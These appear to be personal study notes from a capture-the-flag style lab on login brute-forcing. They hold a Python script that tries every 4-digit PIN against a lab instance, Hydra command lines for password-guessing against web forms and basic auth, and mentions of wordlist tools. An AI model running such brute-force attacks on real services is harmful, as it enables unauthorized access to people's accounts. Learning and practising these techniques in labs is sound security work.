```
import requests

ip = "154.57.164.77"  # Change this to your instance IP address
port = 43830       # Change this to your instance port number

# Try every possible 4-digit PIN (from 0000 to 9999)
for pin in range(10000):
    formatted_pin = f"{pin:04d}"  # Convert the number to a 4-digit string (e.g., 7 becomes "0007")
    print(f"Attempted PIN: {formatted_pin}")

    # Send the request to the server
    response = requests.get(f"http://{ip}:{port}/pin?pin={formatted_pin}")

    # Check if the server responds with success and the flag is found
    if response.ok and 'flag' in response.json():  # .ok means status code is 200 (success)
        print(f"Correct PIN found: {formatted_pin}")
        print(f"Flag: {response.json()['flag']}")
        break
```
Script that tries all the possible combinations of 0000 to 9999.

#### Wordlists
![[Pasted image 20261212035226.png]]


#### Hydra
```
hydra [login_options] [password_options] [attack_options] [service_options]
```

```
hydra -l admin -P passwords.txt www.example.com http-post-form "/login:user=^USER^&pass=^PASS^:S=302"

- Use the username "admin".
- Use the list of passwords from the `passwords.txt` file.
- Target the login form at `/login` on `www.example.com`.
- Employ the `http-post-form` module with the specified form parameters.
- Look for a successful login indicated by the HTTP status code `302`
```

```
hydra -l basic-auth-user -P 2023-200_most_used_passwords.txt 127.0.0.1 http-get / -s 81
```

```
hydra -L users.txt -P pass.txt -f \
154.57.164.81 -s 37311 \
http-post-form "/:username=^USER^&password=^PASS^:F=Invalid credentials"
```

### Medusa

### Custom Wordlist
Username Anarchy  === Custom Wordlist Helper

CUPP === Password helper

